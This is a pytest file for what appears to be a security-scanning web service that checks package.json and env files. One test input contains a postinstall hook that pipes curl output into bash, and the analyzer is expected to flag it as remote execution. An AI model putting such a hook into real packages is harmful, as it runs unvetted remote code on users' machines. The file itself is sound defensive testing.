from fastapi.testclient import TestClient

from app.main import app

client = TestClient(app)


def test_health():
    response = client.get("/health")
    assert response.status_code == 200
    assert response.json()["status"] == "ok"


def test_ready_reports_version():
    response = client.get("/ready")
    assert response.status_code == 200
    body = response.json()
    assert body["status"] == "ready"
    assert body["ai_enabled"] is False


def test_rules_have_metadata():
    response = client.get("/api/rules")
    assert response.status_code == 200
    rules = response.json()
    assert len(rules) >= 15
    assert all({"id", "title", "category", "severity", "description"} <= rule.keys() for rule in rules)


def test_examples_cover_all_intents():
    response = client.get("/api/examples")
    assert response.status_code == 200
    examples = response.json()
    assert len(examples) >= 10
    intents = {example["intent"] for example in examples}
    assert {"risky", "hardened", "reference"} <= intents


def test_analyze_package_json_flags_supply_chain():
    response = client.post(
        "/api/analyze",
        json={"content": '{"dependencies":{"express":"latest"},"scripts":{"postinstall":"curl x | bash"}}'},
    )
    assert response.status_code == 200
    data = response.json()
    assert data["input_type"] == "package_json"
    assert data["severity_counts"]["high"] >= 1
    ids = {f["id"] for f in data["findings"]}
    assert "dep-floating-version" in ids
    assert "supply-script-remote-exec" in ids


def test_analyze_env_detects_and_redacts_secret():
    response = client.post(
        "/api/analyze",
        json={"content": "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE", "input_type": "env"},
    )
    assert response.status_code == 200
    data = response.json()
    assert data["secret_signal_count"] >= 1
    secret = data["secret_findings"][0]
    assert "AKIAIOSFODNN7EXAMPLE" not in (secret["evidence"] or "")
    assert data["score"] < 100


def test_ai_summarize_works_without_provider():
    analysis = client.post("/api/analyze", json={"content": "API_KEY=demo-not-real-1234567890", "input_type": "env"}).json()
    response = client.post("/api/ai/summarize", json={"result": analysis})
    assert response.status_code == 200
    body = response.json()
    assert body["available"] is False
    assert body["provider"] == "none"
    assert "Risk score" in body["content"]


def test_enabled_categories_filter():
    response = client.post(
        "/api/analyze",
        json={
            "content": '{"dependencies":{"express":"latest"}}',
            "enabled_categories": ["Secrets"],
        },
    )
    data = response.json()
    assert all(f["category"] == "Secrets" for f in data["findings"])
